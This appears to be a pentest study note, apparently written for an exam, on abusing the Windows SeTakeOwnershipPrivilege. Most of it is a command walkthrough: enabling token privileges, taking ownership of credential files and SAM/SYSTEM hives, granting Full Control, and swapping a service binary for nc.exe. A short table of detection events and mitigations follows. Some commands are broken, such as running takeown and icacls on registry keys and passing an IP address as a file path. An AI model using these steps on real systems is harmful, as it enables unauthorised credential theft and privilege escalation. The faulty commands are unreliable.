# 13 — SeTakeOwnershipPrivilege
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user has `SeTakeOwnershipPrivilege` (often assigned to Backup/Server Operators, or via GPO abuse).
>
> **FLOW:** ENABLE PRIVILEGE → TAKEOWN → ICACLS → READ/MODIFY
>
> **PRIMARY CHECKS:** `whoami /priv`, `takeown`, `icacls`, `Enable-Privilege.ps1`
>
> **GOAL:** Bypass restrictive ACLs by taking ownership of sensitive files, registry keys, or services, then granting yourself full control to extract credentials or escalate.

---

## 🎯 OBJECTIVE

Exploit `SeTakeOwnershipPrivilege` to gain `WRITE_OWNER` rights over securable objects. This allows you to change the owner of a protected file or registry key to your current user. Once you are the owner, you can use `icacls` to grant yourself `Full Control` (F), completely bypassing the original restrictive ACLs.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag this immediately
.\winPEAS.exe quiet cmd

# Check current token privileges
whoami /priv
```

## Manual

### Target Identification

Look for high-value targets that are normally protected by strict ACLs:
- **Web Configs:** `C:\inetpub\wwwroot\web.config`
- **Registry Hives:** `C:\Windows\System32\config\SAM`, `SYSTEM`, `SECURITY`
- **Credentials:** `*.kdbx` (KeePass), `passwords.txt`, `unattend.xml`
- **Services:** `C:\Program Files\CustomService\config.xml`

> [!CHECK]  
> **Look for:**
> - `SeTakeOwnershipPrivilege` listed as **Disabled** (it is often disabled by default in the token but can be enabled).
> - Files where you get "Access Denied" but you suspect you have the privilege to own them.

---

# 🧭 02 — DECISION TREE

```text
                     SE TAKE OWNERSHIP FOUND
                          │
                          ▼
                 Privilege Enabled?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Enable via      Identify Target Type
              PowerShell          │
                    │      ┌──────┼──────┐
                    ▼      ▼      ▼      ▼
                 Enabled?  File  Reg  Service
                    │      │      │      │
                   YES     ▼      ▼      ▼
                    │   takeown  takeown takeown
                    ▼   icacls   icacls icacls
              Execute Attack   │      │      │
                    │          ▼      ▼      ▼
                    ▼       Read    Dump   Modify
              Verify Access  Creds  Hives  BinPath
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — File Ownership Takeover

> [!WHEN]  
> You need to read a protected file (e.g., a flag, config, or credential file).

### CHECK

```powershell
# Normal access will fail
cat 'C:\Department Shares\Private\IT\cred.txt'
# Error: Access to the path is denied.
```

### EXPLOIT

```powershell
# 1. Enable the privilege (Requires a script like EnableAllTokenPrivs.ps1)
Import-Module .\Enable-Privilege.ps1
.\EnableAllTokenPrivs.ps1

# Verify it is enabled
whoami /priv | findstr TakeOwnership

# 2. Take ownership of the file
takeown /f 'C:\Department Shares\Private\IT\cred.txt'

# 3. Grant yourself Full Control (F)
icacls 'C:\Department Shares\Private\IT\cred.txt' /grant $env:USERNAME:F

# 4. Read the file
cat 'C:\Department Shares\Private\IT\cred.txt'
```

### VERIFY

```powershell
# Confirm ownership changed
Get-Acl 'C:\Department Shares\Private\IT\cred.txt' | Select Owner
```

---

## Attack Vector 2 — Registry Key Takeover

> [!WHEN]  
> You need to access protected registry keys (e.g., stored service credentials or SAM backups).

### EXPLOIT

```cmd
# 1. Take ownership of the registry key recursively
takeown /f "HKLM\SOFTWARE\CustomApp" /r

# 2. Grant full control
icacls "HKLM\SOFTWARE\CustomApp" /grant %USERNAME%:F

# 3. Query the key
reg query "HKLM\SOFTWARE\CustomApp" /v Password
```

> [!WARNING]  
> Modifying critical registry keys (like `SAM` or `SYSTEM` live hives) can destabilize the system. Prefer copying them first if possible.

---

## Attack Vector 3 — Service Binary/Config Manipulation

> [!WHEN]  
> You can take ownership of a service's configuration file or executable directory.

### EXPLOIT

```cmd
# 1. Take ownership of the service directory
takeown /f "C:\Program Files\VulnerableService" /r /d y

# 2. Grant full control
icacls "C:\Program Files\VulnerableService" /grant %USERNAME%:F /t

# 3. Replace the binary or config with a malicious payload
copy C:\tools\nc.exe "C:\Program Files\VulnerableService\service.exe" /Y

# 4. Restart the service (requires additional service permissions, or wait for reboot)
sc stop VulnerableService
sc start VulnerableService
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```powershell
# Verify file access
Get-Content 'C:\path\to\target.txt'

# Verify registry access
reg query "HKLM\SOFTWARE\Target" 
```

> [!SUCCESS]  
> You have successfully bypassed the original ACL and accessed/modified the protected object.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> `SeTakeOwnershipPrivilege` operations are **destructive** to original ACLs. Reverting them manually is difficult and error-prone.

### Action

```cmd
# If possible, restore original owner (e.g., Administrators or SYSTEM)
# Note: This requires knowing the original owner and having the privilege to set it back.
# In an exam, document the change. In a real engagement, attempt restoration:

# Example restoration (requires Admin rights)
takeown /f 'C:\path\to\file' /a
icacls 'C:\path\to\file' /reset
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SE TAKE OWNERSHIP
│
├── whoami /priv (Check SeTakeOwnership)
├── Enable Privilege (EnableAllTokenPrivs.ps1)
├── takeown /f 172.16.5.25
├── icacls 172.16.5.25 /grant %USERNAME%:F
└── Read / Modify / Extract
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Privs|`whoami /priv \| findstr TakeOwnership`|
|Enable Priv (PS)|`.\EnableAllTokenPrivs.ps1`|
|Take Ownership (File)|`takeown /f "C:\path\file.txt"`|
|Take Ownership (Reg)|`takeown /f "HKLM\SOFTWARE\Key" /r`|
|Grant Permissions|`icacls "C:\path\file.txt" /grant %USERNAME%:F`|
|Check ACL Owner|`Get-Acl "C:\path\file.txt" \| Select Owner`|
|Reset ACL|`icacls "C:\path\file.txt" /reset`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Privilege Enable|Event ID 4673 (Sensitive privilege use)|Remove `SeTakeOwnership` from non-essential accounts|
|Ownership Change|Event ID 4670 (Permissions changed)|Monitor `takeown.exe` execution via EDR|
|ACL Modification|Event ID 4663 / 4656|Implement strict File Integrity Monitoring (FIM)|
|Registry Tampering|Event ID 4657 (Registry value modified)|Audit changes to `HKLM\SOFTWARE` and `HKLM\SYSTEM`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Ownership is the ultimate trump card in Windows ACLs.** If you own an object, you can change its Discretionary Access Control List (DACL) to give yourself any permission you want. Always pair `takeown` with `icacls`.

> [!TLDR]  
> **1. Check Privs → 2. Enable Token Privilege → 3. `takeown /f 172.16.5.25` → 4. `icacls 172.16.5.25 /grant forend:F` → 5. Access.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

